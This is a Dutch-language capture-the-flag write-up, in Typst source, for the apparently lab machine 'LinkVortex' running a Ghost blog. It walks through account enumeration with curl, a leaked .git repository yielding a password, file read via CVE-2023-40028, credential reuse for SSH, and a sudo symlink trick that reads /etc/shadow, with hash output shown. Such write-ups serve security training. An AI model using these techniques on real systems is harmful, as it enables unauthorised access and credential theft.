#import "/template.typ": article

#document(
  "/writeups/linkvortex.html",
  title: "LinkVortex",
  date: datetime(year: 2024, month: 12, day: 21),
  keywords: ("linux", "medium"),
)[
  #show: article

  - Draait op een open source `ghost` blog platform, `v5.58`
  - Er is een `dev.linkvortex.htb` subdomein
  - Alleen poort 22, 80 staan open

  Kijkend naar `http://linkvortex.htb` en de `ghost/api/admin/session` endpoint
  is te achterhalen welke emails aanwezig. Dit geeft namelijk terug _of_ een
  email _of_ wachtwoord incorrect is.

  ```bash
  curl \
    'http://dev.linkvortex.htb/ghost/api/admin/session/' \
    -d username=admin@linkvortex.htb \
    -d password=test \
    -v
  ```

  Hiermee in ieder geval achterhaald dat er een `admin@linkvortex.htb` gebruiker
  is.

  = .git

  Op `dev.linkvortex.htb` staat de git folder open. De bestanden hierin
  downloaden en een kleine `git log` toont dat alle commits voor het `ghost`
  project. Na verder zoeken het volgende gedaan:

  ```bash
  # Alle bestanden uitgecheckt
  git checkout .

  # Hiermee het verschil met tussen HEAD en de laatste commit opgehaald
  git diff HEAD^1
  ```

  Hier is een change aan `api/admin/authentication.test.js` te zien waarbij
  `password=thisissupersafe` is aangepast naar `OctopiFociPilfer45`

  = CVE 2023-40028

  Wanneer ik dit wachtwoord gebruik met de CVE-2023-40028 heb ik toegang tot
  files op de server. Mits de `www-data` user toegang heeft en het path bekend
  is of gegokt kan worden.

  In ieder geval met een read van `/etc/passwd` gevalideerd:

  ```
  root:x:0:0:root:/root:/bin/bash
  node:x:1000:1000::/home/node:/bin/bash
  ```

  Verder zoekend en de install folder van `ghost` in `/var/lib/ghost/` vind ik
  een config file met daarin de volgende gegevens:

  ```json
  "auth": {
    "user": "bob@linkvortex.htb",
    "pass": "fibber-talented-worth"
  }
  ```

  Deze credentials werken ook voor SSH en hiermee gelijk de user flag te pakken.

  = Privesc

  Met `sudo -l` is te zien dat bob een script mag uitvoeren als admin. Namelijk:

  ```bash
  /usr/bin/bash /opt/ghost/clean_symlink.sh *.png
  ```

  Het `clean_symlink.sh` script bevat:

  ```bash
  #!/bin/bash

  QUAR_DIR="/var/quarantined"

  if [ -z $CHECK_CONTENT ];then
    CHECK_CONTENT=false
  fi

  LINK=$1

  if ! [[ "$LINK" =~ \.png$ ]]; then
    /usr/bin/echo "! First argument must be a png file !"
    exit 2
  fi

  if /usr/bin/sudo /usr/bin/test -L $LINK;then
    LINK_NAME=$(/usr/bin/basename $LINK)
    LINK_TARGET=$(/usr/bin/readlink $LINK)
    if /usr/bin/echo "$LINK_TARGET" | /usr/bin/grep -Eq '(etc|root)';then
      /usr/bin/echo "! Trying to read critical files, removing link [ $LINK ] !"
      /usr/bin/unlink $LINK
    else
      /usr/bin/echo "Link found [ $LINK ] , moving it to quarantine"
      /usr/bin/mv $LINK $QUAR_DIR/
      if $CHECK_CONTENT;then
        /usr/bin/echo "Content:"
        /usr/bin/cat $QUAR_DIR/$LINK_NAME 2>/dev/null
      fi
    fi
  fi
  ```

  Dit script kan gebruikt worden om `*.png` symlinks op te ruimen. Deze worden
  dan in `/var/quarantined` gezet met volledige leesrechten. Het idee is dus als
  volgt:

  - Maak een symlink naar een interessant bestand, zoals `/etc/shadow`
  - Ruimen die op via dit script
  - Lezen daarna dit bestand uit
  - Profit

  Nu wordt `/etc` en `/root` wel geblokkeerd maar dit is te omzeilen via een
  symlink naar deze folders.

  ```bash
  export CHECK_CONTENT=true # Dit is nodig zodat het script log output toont
  cd /tmp/freckles

  ln -s /etc foo
  ln -s /tmp/freckles/foo/shadow bar.png

  sudo /usr/bin/bash /opt/ghost/clean_symlink.sh bar.png
  ```

  #quote[
    Wat we nu hebben is een bestand genaamd `/tmp/freckles/bar.png`, deze
    verwijst naar de `/tmp/freckles/foo/` folder, wat een symlink is naar
    `/etc/`. Via via verwijst `bar.png` dus naar `/etc/shadow`
  ]

  En hiermee is file-read als root mogelijk:

  ```
  bob@linkvortex:/tmp/freckles$ sudo /usr/bin/bash /opt/ghost/clean_symlink.sh l.png
  Link found [ l.png ] , moving it to quarantine
  Content:
  root:$y$j9T$C3zg87gHwrCXO0vl4igIh/$iisf9sVwilKAi7mI5p1FqQslJWM9t2.YUWznIPC/XIA:19
  bob:$6$rounds=656000$4p3mw8hAd9ir.25f$ocGm9nW1TM2AB8Z.l0K.hi43bOrm3oxQsaKFACMoS2U
  ```

  En dit is ook te gebruiken om de `/root/root.txt` uit te lezen
]
